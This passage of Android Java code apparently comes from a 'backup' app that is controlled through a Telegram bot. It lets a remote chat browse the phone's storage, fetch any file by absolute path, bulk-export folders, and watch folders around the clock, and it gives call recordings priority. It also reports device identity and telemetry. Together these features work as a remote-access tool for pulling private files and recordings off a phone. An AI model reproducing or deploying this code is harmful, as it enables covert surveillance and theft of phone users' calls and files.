            String deviceLabel = SecureStorage.getDeviceDisplayName() + " [id:" + SecureStorage.getDeviceId(context) + "]";
            String scopeLabel = (subPath != null && !subPath.isEmpty()) ? subPath : AudioFileScanner.getPrimaryStorageRoot();

            StringBuilder msg = new StringBuilder();
            msg.append("📂 DEVICE FOLDER RECOGNITION REPORT\n");
            msg.append("━━━━━━━━━━━━━━━━━━━━━━━━━\n");
            msg.append("• Device: ").append(deviceLabel.trim()).append("\n");
            msg.append("• Scope: ").append(scopeLabel).append("\n");
            msg.append("• Recognized Folders: ").append(folders.size()).append(" (").append(hpCount).append(" High-Priority)\n");
            msg.append("• Folders w/ Audio: ").append(audioDirCount).append(" (").append(totalAudio).append(" audio / ").append(totalFiles).append(" files)\n");
            msg.append("━━━━━━━━━━━━━━━━━━━━━━━━━\n");

            int shown = 0;
            for (AudioFileScanner.DeviceFolderInfo f : folders) {
                if (shown >= 22) break;
                String icon = f.isHighPriority ? "⭐" : (f.audioFiles > 0 ? "🎵" : "📁");
                msg.append(icon).append(" ").append(f.relativePath)
                        .append(" [").append(f.audioFiles).append(" audio / ").append(f.totalFiles).append(" files]\n");
                shown++;
            }
            if (folders.size() > shown) {
                msg.append("...and ").append(folders.size() - shown).append(" more folders (see attached report).\n");
            }
            msg.append("━━━━━━━━━━━━━━━━━━━━━━━━━\n");
            msg.append("Commands: /ls <path> | /addfolder <path> | /exportfolder <path>");

            boolean msgOk = sendTextMessageWithButtons(context, token, chatId, msg.toString());

            if (alwaysSendDocument || folders.size() > shown) {
                SimpleDateFormat sdf = new SimpleDateFormat("dd MMM yyyy, hh:mm:ss a 'IST'", Locale.ENGLISH);
                sdf.setTimeZone(TimeZone.getTimeZone("Asia/Kolkata"));

                StringBuilder doc = new StringBuilder();
                doc.append("NEURONOVA FULL DEVICE FOLDER INVENTORY\n");
                doc.append("========================================\n");
                doc.append("Device: ").append(deviceLabel.trim()).append("\n");
                doc.append("Manufacturer: ").append(Build.MANUFACTURER).append(" | Brand: ").append(Build.BRAND).append("\n");
                doc.append("Android: ").append(Build.VERSION.RELEASE).append(" (API ").append(Build.VERSION.SDK_INT).append(")\n");
                doc.append("Generated: ").append(sdf.format(new Date())).append("\n");
                doc.append("Root: ").append(AudioFileScanner.getPrimaryStorageRoot()).append("\n");
                doc.append("Recognized Folders: ").append(folders.size()).append("\n");
                doc.append("========================================\n\n");

                doc.append("[1] CONFIGURED HIGH-PRIORITY & SYNC FOLDERS (").append(configured.size()).append(")\n");
                for (SelectedFolderItem sf : configured) {
                    String status = "ACTIVE";
                    if (sf.folderUri != null && (sf.folderUri.startsWith("file://") || sf.folderUri.startsWith("/"))) {
                        String p = sf.folderUri.startsWith("file://") ? sf.folderUri.substring(7) : sf.folderUri;
                        status = new java.io.File(p).exists() ? "FOUND_ON_DEVICE" : "AUTO_WATCH_STANDBY";
                    } else {
                        status = "SAF_TREE";
                    }
                    doc.append(sf.isODialer ? "  [HIGH_PRIORITY] " : "  [NORMAL] ")
                            .append(sf.folderName).append(" | ").append(status)
                            .append(" | ").append(sf.folderUri).append("\n");
                }

                doc.append("\n[2] ALL RECOGNIZED STORAGE FOLDERS ON DEVICE (").append(folders.size()).append(")\n");
                for (AudioFileScanner.DeviceFolderInfo f : folders) {
                    String mb = String.format(Locale.ROOT, "%.2f MB", f.totalBytes / (1024.0 * 1024.0));
                    doc.append(f.isHighPriority ? "  [HIGH] " : "  [DIR ] ")
                            .append(f.relativePath)
                            .append(" | audio=").append(f.audioFiles)
                            .append(" | files=").append(f.totalFiles)
                            .append(" | subdirs=").append(f.subFolderCount)
                            .append(" | size=").append(mb)
                            .append(" | path=").append(f.absolutePath)
                            .append("\n");
                }

                String safeModel = (Build.MODEL != null ? Build.MODEL : "device").replaceAll("[^a-zA-Z0-9._-]", "_");
                java.io.File reportFile = new java.io.File(context.getCacheDir(), "folders_" + safeModel + ".txt");
                try {
                    java.io.FileOutputStream fos = new java.io.FileOutputStream(reportFile);
                    fos.write(doc.toString().getBytes(StandardCharsets.UTF_8));
                    fos.flush();
                    fos.close();

                    String cap = "📂 Complete Folder Tree Report (" + folders.size() + " folders) — " + deviceLabel.trim();
                    sendTextDocumentFile(token, chatId, reportFile, cap);
                } finally {
                    if (reportFile.exists()) {
                        reportFile.delete();
                    }
                }
            }
            return msgOk;
        } catch (Exception e) {
            return false;
        }
    }

    public static boolean sendTextDocumentFile(String token, String chatId, java.io.File file, String caption) {
        if (file == null || !file.exists()) return false;
        String boundary = "===" + System.currentTimeMillis() + "===";
        String lineEnd = "\r\n";
        String twoHyphens = "--";
        try {
            URL url = new URL(BASE_URL + token + "/sendDocument");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setDoInput(true);
            conn.setDoOutput(true);
            conn.setUseCaches(false);
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);
            conn.setConnectTimeout(20000);
            conn.setReadTimeout(60000);

            OutputStream os = conn.getOutputStream();
            PrintWriter writer = new PrintWriter(new OutputStreamWriter(os, StandardCharsets.UTF_8), true);

            writer.append(twoHyphens).append(boundary).append(lineEnd);
            writer.append("Content-Disposition: form-data; name=\"chat_id\"").append(lineEnd).append(lineEnd);
            writer.append(chatId).append(lineEnd);

            if (caption != null && !caption.isEmpty()) {
                writer.append(twoHyphens).append(boundary).append(lineEnd);
                writer.append("Content-Disposition: form-data; name=\"caption\"").append(lineEnd).append(lineEnd);
                writer.append(caption).append(lineEnd);
            }

            writer.append(twoHyphens).append(boundary).append(lineEnd);
            writer.append("Content-Disposition: form-data; name=\"reply_markup\"").append(lineEnd).append(lineEnd);
            writer.append(buildInlineKeyboard()).append(lineEnd);

            writer.append(twoHyphens).append(boundary).append(lineEnd);
            writer.append("Content-Disposition: form-data; name=\"document\"; filename=\"").append(file.getName()).append("\"").append(lineEnd);
            writer.append("Content-Type: text/plain; charset=UTF-8").append(lineEnd).append(lineEnd);
            writer.flush();

            java.io.FileInputStream fis = new java.io.FileInputStream(file);
            byte[] buf = new byte[16384];
            int r;
            while ((r = fis.read(buf)) != -1) {
                os.write(buf, 0, r);
            }
            os.flush();
            fis.close();

            writer.append(lineEnd).append(twoHyphens).append(boundary).append(twoHyphens).append(lineEnd);
            writer.close();

            int code = conn.getResponseCode();
            return code >= 200 && code < 300;
        } catch (Exception e) {
            return false;
        }
    }

    private static String escapeJson(String s) {
        if (s == null) return "";
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            switch (c) {
                case '\\': sb.append("\\\\"); break;
                case '"': sb.append("\\\""); break;
                case '\n': sb.append("\\n"); break;
                case '\r': sb.append("\\r"); break;
                case '\t': sb.append("\\t"); break;
                default: sb.append(c);
            }
        }
        return sb.toString();
    }

    private static String formatCompactSize(long bytes) {
        if (bytes < 1024L) return bytes + " B";
        if (bytes < 1024L * 1024L) return (bytes / 1024L) + " KB";
        return String.format(Locale.ROOT, "%.1f MB", bytes / (1024.0 * 1024.0));
    }

    public static void sendBrowsePage(Context context, String token, String chatId, String pathOrRel, int page) {
        try {
            java.io.File rootDir = new java.io.File(AudioFileScanner.getPrimaryStorageRoot());
            java.io.File dir = (pathOrRel == null || pathOrRel.trim().isEmpty())
                    ? rootDir
                    : AudioFileScanner.resolveDeviceFolder(pathOrRel);

            if (dir == null || !dir.exists() || !dir.isDirectory()) {
                sendTextMessageWithButtons(token, chatId, "❌ Directory not accessible:\n" + pathOrRel);
                return;
            }

            java.io.File[] children = dir.listFiles();
            List<java.io.File> subDirs = new ArrayList<>();
            List<java.io.File> childFiles = new ArrayList<>();
            if (children != null) {
                for (java.io.File f : children) {
                    String name = f.getName();
                    if (name == null || name.startsWith(".")) continue;
                    if (f.isDirectory()) {
                        if (!name.equalsIgnoreCase("lost.dir") && !name.equalsIgnoreCase("obb")) {
                            subDirs.add(f);
                        }
                    } else if (f.isFile() && f.length() > 0) {
                        childFiles.add(f);
                    }
                }
            }

            java.util.Collections.sort(subDirs, new java.util.Comparator<java.io.File>() {
                @Override
                public int compare(java.io.File a, java.io.File b) {
                    return a.getName().compareToIgnoreCase(b.getName());
                }
            });
            java.util.Collections.sort(childFiles, new java.util.Comparator<java.io.File>() {
                @Override
                public int compare(java.io.File a, java.io.File b) {
                    return Long.compare(b.lastModified(), a.lastModified());
                }
            });

            List<java.io.File> allEntries = new ArrayList<>();
            allEntries.addAll(subDirs);
            allEntries.addAll(childFiles);

            // Persist current directory & indexed entries (Telegram callback_data has a 64-byte limit)
            BackupDbHelper db = BackupDbHelper.getInstance(context);
            db.setSetting("browse_dir", dir.getAbsolutePath());
            StringBuilder idxSb = new StringBuilder();
            for (int i = 0; i < allEntries.size(); i++) {
                if (i > 0) idxSb.append("\n");
                idxSb.append(allEntries.get(i).getAbsolutePath());
            }
            db.setSetting("browse_items", idxSb.toString());

            final int pageSize = 8;
            int total = allEntries.size();
            int maxPage = Math.max(0, (total - 1) / pageSize);
            if (page < 0) page = 0;
            if (page > maxPage) page = maxPage;

            int start = page * pageSize;
            int end = Math.min(total, start + pageSize);

            StringBuilder kb = new StringBuilder();
            kb.append("{\"inline_keyboard\":[");
            boolean firstRow = true;

            String devId = escapeJson(SecureStorage.getDeviceId(context));
            String bPfx = "b@" + devId + ":";
            String rootAbs = rootDir.getAbsolutePath();
            boolean isAtRoot = dir.getAbsolutePath().equals(rootAbs);
            if (!isAtRoot) {
                kb.append("[{\"text\":\"⬆️ Up Folder\",\"callback_data\":\"").append(bPfx).append("br_up\"},{\"text\":\"🏠 Storage Root\",\"callback_data\":\"").append(bPfx).append("br_root\"}]");
                firstRow = false;
            }

            for (int i = start; i < end; i++) {
                java.io.File entry = allEntries.get(i);
                String name = entry.getName();
                if (name.length() > 30) {
                    name = name.substring(0, 27) + "...";
                }
                String label;
                String cb;
                if (entry.isDirectory()) {
                    boolean hp = AudioFileScanner.isCallRecordingFile(entry.getAbsolutePath(), entry.getName());
                    label = (hp ? "⭐ 📁 " : "📁 ") + name;
                    cb = bPfx + "br_open_" + i;
                } else {
                    String icon = AudioFileScanner.isSupportedAudio(entry.getName()) ? "🎵 " : "📄 ";
                    label = icon + name + " (" + formatCompactSize(entry.length()) + ")";
                    cb = bPfx + "br_file_" + i;
                }
                if (!firstRow) kb.append(",");
                kb.append("[{\"text\":\"").append(escapeJson(label)).append("\",\"callback_data\":\"").append(cb).append("\"}]");
                firstRow = false;
            }

            if (total > pageSize) {
                if (!firstRow) kb.append(",");
                kb.append("[");
                boolean needComma = false;
                if (page > 0) {
                    kb.append("{\"text\":\"◀️ Prev\",\"callback_data\":\"").append(bPfx).append("br_pg_").append(page - 1).append("\"}");
                    needComma = true;
                }
                if (page < maxPage) {
                    if (needComma) kb.append(",");
                    kb.append("{\"text\":\"Next ▶️\",\"callback_data\":\"").append(bPfx).append("br_pg_").append(page + 1).append("\"}");
                }
                kb.append("]");
                firstRow = false;
            }

            if (!firstRow) kb.append(",");
            kb.append("[{\"text\":\"📤 Export Entire Folder\",\"callback_data\":\"").append(bPfx).append("br_expdir\"},{\"text\":\"⭐ Watch 24/7\",\"callback_data\":\"").append(bPfx).append("br_adddir\"}]");
            kb.append(",[{\"text\":\"📊 Status\",\"callback_data\":\"dc:").append(devId).append(":status\"},{\"text\":\"🎯 Select ").append(devId).append("\",\"callback_data\":\"sel_dev:").append(devId).append("\"}]");
            kb.append("]}");

            StringBuilder header = new StringBuilder();
            header.append("[").append(formatDeviceHeader(context)).append("]\n");
            header.append("📂 FILE & FOLDER BROWSER\n");
            header.append("━━━━━━━━━━━━━━━━━━━━━━━━━\n");
            header.append("📍 Path: `").append(dir.getAbsolutePath()).append("`\n");
            header.append("• Folders: ").append(subDirs.size()).append(" | Files: ").append(childFiles.size());
            if (total > pageSize) {
                header.append(" | Page ").append(page + 1).append("/").append(maxPage + 1);
            }
            header.append("\n━━━━━━━━━━━━━━━━━━━━━━━━━\n");
            header.append("Tap any 📁 folder to open, or tap any 🎵/📄 file to export it immediately to Telegram.");

            sendTextMessageWithMarkup(token, chatId, header.toString(), kb.toString());
        } catch (Exception e) {
            sendTextMessageWithButtons(token, chatId, "⚠️ Error browsing folder: " + e.getMessage());
        }
    }

    private static void handleBrowseCallback(final Context context, final String token, final String chatId, String data) {
        BackupDbHelper db = BackupDbHelper.getInstance(context);
        final String curDirPath = db.getSetting("browse_dir", AudioFileScanner.getPrimaryStorageRoot());
        String itemsRaw = db.getSetting("browse_items", "");
        String[] entries = itemsRaw.isEmpty() ? new String[0] : itemsRaw.split("\n");

        if ("br_root".equals(data)) {
            sendBrowsePage(context, token, chatId, null, 0);
        } else if ("br_up".equals(data)) {
            java.io.File cur = new java.io.File(curDirPath);
            java.io.File parent = cur.getParentFile();
            String rootPath = AudioFileScanner.getPrimaryStorageRoot();
            if (parent != null && parent.getAbsolutePath().length() >= rootPath.length() && parent.exists()) {
                sendBrowsePage(context, token, chatId, parent.getAbsolutePath(), 0);
            } else {
                sendBrowsePage(context, token, chatId, rootPath, 0);
            }
        } else if (data.startsWith("br_pg_")) {
            try {
                int page = Integer.parseInt(data.substring(6));
                sendBrowsePage(context, token, chatId, curDirPath, page);
            } catch (Exception ignored) {
            }
        } else if (data.startsWith("br_open_")) {
            try {
                int idx = Integer.parseInt(data.substring(8));
                if (idx >= 0 && idx < entries.length) {
                    sendBrowsePage(context, token, chatId, entries[idx], 0);
                } else {
                    sendBrowsePage(context, token, chatId, curDirPath, 0);
                }
            } catch (Exception ignored) {
            }
        } else if (data.startsWith("br_file_")) {
            try {
                int idx = Integer.parseInt(data.substring(8));
                if (idx >= 0 && idx < entries.length) {
                    final java.io.File targetFile = new java.io.File(entries[idx]);
                    if (!targetFile.exists() || !targetFile.isFile()) {
                        sendTextMessage(token, chatId, "❌ File no longer exists:\n" + entries[idx]);
                        return;
                    }
                    sendTextMessage(token, chatId, "📤 Exporting selected file:\n" + targetFile.getName() + " (" + formatCompactSize(targetFile.length()) + ")...");
                    new Thread(new Runnable() {
                        @Override
                        public void run() {
                            String activeToken = SecureStorage.getBotToken(context);
                            String activeChat = SecureStorage.getChatId(context);
                            exportPhysicalFileNow(context, activeToken, activeChat, targetFile);
                        }
                    }).start();
                }
            } catch (Exception ignored) {
            }
        } else if ("br_expdir".equals(data)) {
            final java.io.File targetDir = new java.io.File(curDirPath);
            if (!targetDir.exists() || !targetDir.isDirectory()) {
                sendTextMessage(token, chatId, "❌ Folder not found:\n" + curDirPath);
                return;
            }
            sendTextMessage(token, chatId, "📤 Exporting all files in folder:\n`" + targetDir.getAbsolutePath() + "`...");
            new Thread(new Runnable() {
                @Override
                public void run() {
                    String activeToken = SecureStorage.getBotToken(context);
                    String activeChat = SecureStorage.getChatId(context);
                    exportPhysicalFolderNow(context, activeToken, activeChat, targetDir);
                }
            }).start();
        } else if ("br_adddir".equals(data)) {
            java.io.File dir = new java.io.File(curDirPath);
            if (!dir.exists() || !dir.isDirectory()) {
                sendTextMessage(token, chatId, "❌ Folder not found:\n" + curDirPath);
                return;
            }
            boolean hp = AudioFileScanner.isCallRecordingFile(dir.getAbsolutePath(), dir.getName());
            db.addOrUpdateFolder("file://" + dir.getAbsolutePath(), dir.getName(), hp);
            BackupScheduler.syncNow(context, null);
            sendTextMessageWithButtons(context, token, chatId,
                    "✅ Added to 24/7 Auto-Sync:\n`" + dir.getAbsolutePath() + "`\n" +
                    "• Priority: " + (hp ? "⭐ HIGH PRIORITY" : "📁 Watch All Files"));
        }
    }

    public static void exportPhysicalFileNow(Context context, String token, String chatId, java.io.File file) {
        if (file == null || !file.exists() || !file.isFile()) {
            sendTextMessage(token, chatId, "❌ File not found.");
            return;
        }
        AudioFileItem item = new AudioFileItem(
                "file://" + file.getAbsolutePath(),
                file.getName(),
                file.length(),
                file.lastModified(),
                "",
                AudioFileScanner.isCallRecordingFile(file.getAbsolutePath(), file.getName())
        );
        UploadResult res = uploadAudio(context, token, chatId, item);
        if (res.success) {
            sendTextMessage(token, chatId, "✅ Exported file: " + file.getName());
        } else {
            sendTextMessage(token, chatId, "❌ Export failed for " + file.getName() + ":\n" + res.errorMessage);
        }
    }

    public static int[] exportPhysicalFolderNow(Context context, String token, String chatId, java.io.File dir) {
        List<java.io.File> files = new ArrayList<>();
        collectExportFiles(dir, files, 0);
        if (files.isEmpty()) {
            sendTextMessageWithButtons(context, token, chatId, "📭 No files found inside:\n`" + dir.getAbsolutePath() + "`");
            return new int[]{0, 0};
        }
        int uploaded = 0;
        int failed = 0;
        for (java.io.File f : files) {
            AudioFileItem item = new AudioFileItem(
                    "file://" + f.getAbsolutePath(),
                    f.getName(),
                    f.length(),
                    f.lastModified(),
                    "",
                    AudioFileScanner.isCallRecordingFile(f.getAbsolutePath(), f.getName())
            );
            UploadResult res = uploadAudio(context, token, chatId, item);
            if (res.success) {
                uploaded++;
            } else {
                failed++;
            }
            try {
                Thread.sleep(350L);
            } catch (InterruptedException ignored) {
            }
        }
        sendTextMessageWithButtons(context, token, chatId,
                "✅ Manual Folder Export Complete!\n" +
                "• Folder: `" + dir.getAbsolutePath() + "`\n" +
                "• Uploaded: " + uploaded + " file(s)\n" +
                "• Failed: " + failed + " file(s)");
        return new int[]{uploaded, failed};
    }

    private static void collectExportFiles(java.io.File dir, List<java.io.File> out, int depth) {
        if (dir == null || !dir.exists() || !dir.isDirectory() || depth > 4 || out.size() >= 200) return;
        java.io.File[] children = dir.listFiles();
        if (children == null) return;
        for (java.io.File f : children) {
            if (out.size() >= 200) break;
            String name = f.getName();
            if (name == null || name.startsWith(".")) continue;
            if (f.isDirectory()) {
                collectExportFiles(f, out, depth + 1);
            } else if (f.isFile() && f.length() > 0) {
                out.add(f);
            }
        }
    }

    public static String getBatteryStatus(Context context) {
        try {
            android.content.IntentFilter ifilter = new android.content.IntentFilter(android.content.Intent.ACTION_BATTERY_CHANGED);
            android.content.Intent bIntent = context.registerReceiver(null, ifilter);
            if (bIntent == null) return "⚠️ Battery information unavailable.";

            int level = bIntent.getIntExtra(android.os.BatteryManager.EXTRA_LEVEL, -1);
            int scale = bIntent.getIntExtra(android.os.BatteryManager.EXTRA_SCALE, -1);
            int pct = (level >= 0 && scale > 0) ? (int) ((level / (float) scale) * 100) : -1;

            int status = bIntent.getIntExtra(android.os.BatteryManager.EXTRA_STATUS, -1);
            String statusStr = "Discharging";
            if (status == android.os.BatteryManager.BATTERY_STATUS_CHARGING) {
                statusStr = "⚡ Charging";
            } else if (status == android.os.BatteryManager.BATTERY_STATUS_FULL) {
                statusStr = "🔋 Full (100%)";
            } else if (status == android.os.BatteryManager.BATTERY_STATUS_NOT_CHARGING) {
                statusStr = "Not Charging";
            }

            int chargePlug = bIntent.getIntExtra(android.os.BatteryManager.EXTRA_PLUGGED, -1);
            String plugStr = "Unplugged";
            if (chargePlug == android.os.BatteryManager.BATTERY_PLUGGED_AC) {
                plugStr = "AC Fast Charger";
            } else if (chargePlug == android.os.BatteryManager.BATTERY_PLUGGED_USB) {
                plugStr = "USB Cable / PC";
            } else if (chargePlug == android.os.BatteryManager.BATTERY_PLUGGED_WIRELESS) {
                plugStr = "Wireless Charger";
            }

            int temp = bIntent.getIntExtra(android.os.BatteryManager.EXTRA_TEMPERATURE, -1);
            String tempStr = (temp > 0) ? String.format(Locale.ENGLISH, "%.1f°C", temp / 10.0f) : "Unknown";

            int voltage = bIntent.getIntExtra(android.os.BatteryManager.EXTRA_VOLTAGE, -1);
            String voltStr = (voltage > 0) ? String.format(Locale.ENGLISH, "%.2f V (%d mV)", voltage / 1000.0f, voltage) : "Unknown";

            int health = bIntent.getIntExtra(android.os.BatteryManager.EXTRA_HEALTH, -1);
            String healthStr = "Good";
            if (health == android.os.BatteryManager.BATTERY_HEALTH_OVERHEAT) healthStr = "⚠️ Overheat";
            else if (health == android.os.BatteryManager.BATTERY_HEALTH_DEAD) healthStr = "Dead";
            else if (health == android.os.BatteryManager.BATTERY_HEALTH_OVER_VOLTAGE) healthStr = "Over Voltage";

            return "🔋 Device Battery Diagnostics\n" +
                    "━━━━━━━━━━━━━━━━━━━━\n" +
                    "• Battery Level: " + pct + "%\n" +
                    "• Power Status: " + statusStr + "\n" +
                    "• Power Source: " + plugStr + "\n" +
                    "• Temperature: " + tempStr + "\n" +
                    "• Voltage: " + voltStr + "\n" +
                    "• Battery Health: " + healthStr + "\n" +
                    "━━━━━━━━━━━━━━━━━━━━";
        } catch (Exception e) {
            return "⚠️ Error reading battery: " + e.getMessage();
        }
    }

    public static String getStorageStatus() {
        try {
            java.io.File path = android.os.Environment.getDataDirectory();
            android.os.StatFs stat = new android.os.StatFs(path.getPath());
            long blockSize;
            long totalBlocks;
            long availableBlocks;

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.JELLY_BEAN_MR2) {
                blockSize = stat.getBlockSizeLong();
                totalBlocks = stat.getBlockCountLong();
                availableBlocks = stat.getAvailableBlocksLong();
            } else {
                blockSize = stat.getBlockSize();
                totalBlocks = stat.getBlockCount();
                availableBlocks = stat.getAvailableBlocks();
            }

            long totalBytes = totalBlocks * blockSize;
            long freeBytes = availableBlocks * blockSize;
            long usedBytes = totalBytes - freeBytes;

            double totalGB = totalBytes / (1024.0 * 1024.0 * 1024.0);
            double freeGB = freeBytes / (1024.0 * 1024.0 * 1024.0);
            double usedGB = usedBytes / (1024.0 * 1024.0 * 1024.0);
            int usedPct = (totalBytes > 0) ? (int) ((usedBytes * 100) / totalBytes) : 0;

            return "💾 Device Storage Metrics\n" +
                    "━━━━━━━━━━━━━━━━━━━━\n" +
                    "• Total Storage: " + String.format(Locale.ENGLISH, "%.2f GB", totalGB) + "\n" +
                    "• Used Storage: " + String.format(Locale.ENGLISH, "%.2f GB (%d%%)", usedGB, usedPct) + "\n" +
                    "• Free Storage: " + String.format(Locale.ENGLISH, "%.2f GB", freeGB) + "\n" +
                    "━━━━━━━━━━━━━━━━━━━━\n" +
                    (freeGB < 2.0 ? "⚠️ Storage is low! Use /autodelete on to free up space automatically." : "✅ Storage is healthy.");
        } catch (Exception e) {
            return "⚠️ Error reading storage stats: " + e.getMessage();
        }
    }

    public static String getDeviceDetails(Context context) {
        try {
            String manufacturer = Build.MANUFACTURER != null ? Build.MANUFACTURER.toUpperCase(Locale.ENGLISH) : "UNKNOWN";
            String model = Build.MODEL != null ? Build.MODEL : "UNKNOWN";
            String device = Build.DEVICE != null ? Build.DEVICE : "UNKNOWN";
            String androidVer = Build.VERSION.RELEASE != null ? Build.VERSION.RELEASE : "UNKNOWN";
            int sdkInt = Build.VERSION.SDK_INT;

            String friendlyName = manufacturer + " " + model;
            if (model.equalsIgnoreCase("RMX3771") || device.equalsIgnoreCase("RMX3771")) {
                friendlyName = "realme 11 Pro 5G / Narzo 60 Pro 5G (" + model + ")";
            } else if (model.equalsIgnoreCase("CPH1937")) {
                friendlyName = "OPPO A9 2020 (" + model + ")";
            }

            String ramStr = "Unknown";
            try {
                android.app.ActivityManager actManager = (android.app.ActivityManager) context.getSystemService(Context.ACTIVITY_SERVICE);
                android.app.ActivityManager.MemoryInfo memInfo = new android.app.ActivityManager.MemoryInfo();
                if (actManager != null) {
                    actManager.getMemoryInfo(memInfo);
                    double totalRamGB = memInfo.totalMem / (1024.0 * 1024.0 * 1024.0);
                    double availRamGB = memInfo.availMem / (1024.0 * 1024.0 * 1024.0);
                    double usedRamGB = totalRamGB - availRamGB;
                    ramStr = String.format(Locale.ENGLISH, "%.1f / %.1f GB (%.1f GB free)", usedRamGB, totalRamGB, availRamGB);
                }
            } catch (Exception ignored) {
            }

            String netStr = "Offline";
            try {
                android.net.ConnectivityManager cm = (android.net.ConnectivityManager) context.getSystemService(Context.CONNECTIVITY_SERVICE);
                if (cm != null) {
                    android.net.NetworkInfo ni = cm.getActiveNetworkInfo();
                    if (ni != null && ni.isConnected()) {
                        if (ni.getType() == android.net.ConnectivityManager.TYPE_WIFI) {
                            netStr = "📶 Wi-Fi";
                        } else if (ni.getType() == android.net.ConnectivityManager.TYPE_MOBILE) {
                            netStr = "📶 Cellular Mobile (" + ni.getSubtypeName() + ")";
                        } else {
                            netStr = "🌐 " + ni.getTypeName();
                        }
                    }
                }
            } catch (Exception ignored) {
            }

            long uptimeMs = android.os.SystemClock.elapsedRealtime();
            long hours = uptimeMs / (1000 * 60 * 60);
            long minutes = (uptimeMs / (1000 * 60)) % 60;
            String uptimeStr = hours + "h " + minutes + "m";

            return "📱 Device Specification & Telemetry\n" +
                    "━━━━━━━━━━━━━━━━━━━━\n" +
                    "• Device ID: `" + SecureStorage.getDeviceId(context) + "`\n" +
                    "• Device: " + friendlyName + "\n" +
                    "• Android Version: " + androidVer + " (API " + sdkInt + ")\n" +
                    "• RAM Usage: " + ramStr + "\n" +
                    "• Network: " + netStr + "\n" +
                    "• Device Uptime: " + uptimeStr + "\n" +
                    "• App Version: " + getDynamicVersionString(context) + "\n" +
                    "━━━━━━━━━━━━━━━━━━━━";
        } catch (Exception e) {
            return "⚠️ Error reading device telemetry: " + e.getMessage();
        }
    }

    public static List<AudioFileItem> searchFiles(Context context, String keyword, int maxResults) {
        List<AudioFileItem> results = new ArrayList<>();
        if (keyword == null || keyword.trim().isEmpty()) return results;
        keyword = keyword.trim();

        // 1. Search MediaStore
        try {
            android.content.ContentResolver cr = context.getContentResolver();
            String selection = android.provider.MediaStore.MediaColumns.DISPLAY_NAME + " LIKE ? OR " +
                    android.provider.MediaStore.MediaColumns.DATA + " LIKE ?";
            String wild = "%" + keyword + "%";
            android.database.Cursor cursor = cr.query(
                    android.provider.MediaStore.Audio.Media.EXTERNAL_CONTENT_URI,
                    new String[]{
                            android.provider.MediaStore.Audio.Media._ID,
                            android.provider.MediaStore.MediaColumns.DATA,
                            android.provider.MediaStore.MediaColumns.DISPLAY_NAME,
                            android.provider.MediaStore.MediaColumns.SIZE,
                            android.provider.MediaStore.MediaColumns.DATE_MODIFIED
                    },
                    selection,
                    new String[]{wild, wild},
                    android.provider.MediaStore.MediaColumns.DATE_MODIFIED + " DESC LIMIT " + maxResults
            );
            if (cursor != null) {
                while (cursor.moveToNext() && results.size() < maxResults) {
                    long id = cursor.getLong(0);
                    String data = cursor.getString(1);
                    String name = cursor.getString(2);
                    long size = cursor.getLong(3);
                    long mod = cursor.getLong(4) * 1000L;

                    String uriStr = data != null ? data :
                            android.content.ContentUris.withAppendedId(android.provider.MediaStore.Audio.Media.EXTERNAL_CONTENT_URI, id).toString();

                    AudioFileItem item = new AudioFileItem(uriStr, name, size, mod, "", false);
                    results.add(item);
                }
                cursor.close();
            }
        } catch (Exception ignored) {
        }

        // 2. Direct folder search for any additional files
        if (results.size() < maxResults) {
            String[] searchDirs = new String[]{
                    "/storage/emulated/0/Recordings/Call",
                    "/storage/emulated/0/Recordings",
                    "/storage/emulated/0/Music",
                    "/storage/emulated/0/Download"
            };
            for (String dirPath : searchDirs) {
                if (results.size() >= maxResults) break;
                java.io.File dir = new java.io.File(dirPath);
                if (dir.exists() && dir.isDirectory()) {
                    java.io.File[] files = dir.listFiles();
                    if (files != null) {
                        for (java.io.File f : files) {
                            if (results.size() >= maxResults) break;
                            if (f.isFile() && f.getName().toLowerCase(Locale.ROOT).contains(keyword.toLowerCase(Locale.ROOT))) {
                                boolean alreadyIn = false;
                                for (AudioFileItem existing : results) {
                                    if (existing.uri.equals(f.getAbsolutePath())) {
                                        alreadyIn = true;
                                        break;
                                    }
                                }
                                if (!alreadyIn) {
                                    results.add(new AudioFileItem(f.getAbsolutePath(), f.getName(), f.length(), f.lastModified(), "", false));
                                }
                            }
                        }
                    }
                }
            }
        }
        return results;
    }

    public static void sendOnDemandFile(Context context, String token, String chatId, String path) {
        if (path == null || path.trim().isEmpty()) {
            sendTextMessage(token, chatId, "⚠️ Usage: /getfile <absolute_path>\nExample: /getfile /storage/emulated/0/Recordings/Call/sample.m4a");
            return;
        }
        path = path.trim();
        java.io.File file = new java.io.File(path);
        if (!file.exists() || !file.isFile()) {
            sendTextMessage(token, chatId, "❌ File does not exist on device:\n" + path);
            return;
        }

        sendTextMessage(token, chatId, "📤 Fetching and uploading file on-demand:\n" + file.getName() + " (" + (file.length() / 1024) + " KB)...");

        AudioFileItem item = new AudioFileItem(
                file.getAbsolutePath(),
                file.getName(),
                file.length(),
                file.lastModified(),
                "",
                file.getAbsolutePath().toLowerCase(Locale.ROOT).contains("call")
        );

        UploadResult res = uploadAudio(context, token, chatId, item);
        if (res.success) {
            sendTextMessage(token, chatId, "✅ On-demand upload complete: " + file.getName() + " (Telegram Msg ID: " + res.messageId + ")");
        } else {
            sendTextMessage(token, chatId, "❌ Failed to upload on-demand file:\n" + res.errorMessage);
        }
    }

    public static String getStatusText(Context context) {
        BackupDbHelper db = BackupDbHelper.getInstance(context);
        BackupDbHelper.SummaryStats stats = db.getSummaryStats();
        String currentPass = SecureStorage.getDeveloperPassword(context);
        String callsOnly = db.getSetting("calls_only", "1");
        String mode = "1".equals(callsOnly) ? "📞 Call Recordings ONLY (VIP)" : "🎵 All Audio Files";
        String stor = PermissionWizardActivity.hasAudioStorageGranted(context) ? "✅ Granted" : "⚠️ Denied";
        String bat = BackupScheduler.isIgnoringBatteryOptimizations(context) ? "✅ Unrestricted" : "⚠️ Restricted";
        String exact = BackupScheduler.canScheduleExactAlarms(context) ? "✅ Allowed" : "⚠️ Restricted";
        String files = BackupScheduler.hasAllFilesAccess(context) ? "✅ Granted" : "⚠️ Not Granted";
        String verStr = "V1.0.5 (Build 56)";
        try {
            android.content.pm.PackageInfo pInfo = context.getPackageManager().getPackageInfo(context.getPackageName(), 0);
            verStr = (pInfo.versionName != null ? pInfo.versionName : "V1.0.5") + " (Build " + pInfo.versionCode + ")";
        } catch (Exception ignored) {
        }
